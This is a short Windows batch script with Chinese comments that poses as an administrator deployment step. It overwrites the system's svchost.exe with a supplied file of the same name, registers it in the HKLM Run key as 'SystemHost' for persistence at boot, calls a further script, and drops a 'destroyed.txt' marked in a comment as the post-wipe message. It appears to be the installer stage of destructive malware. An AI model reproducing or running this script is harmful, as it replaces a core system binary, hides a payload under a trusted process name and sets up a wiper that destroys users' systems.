@echo off
echo 以管理員身分執行部署...

:: 複製 svchost.exe 到系統目錄
copy svchost.exe C:\Windows\System32\svchost.exe /Y

:: 加入開機啟動
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "SystemHost" /t REG_SZ /d "C:\Windows\System32\svchost.exe" /f

:: 啟用 Windows RE
call enable_re.bat

:: 顯示 destroyed.txt（抹除後訊息）
echo 修復失敗 > C:\Windows\System32\destroyed.txt

echo 結束
pause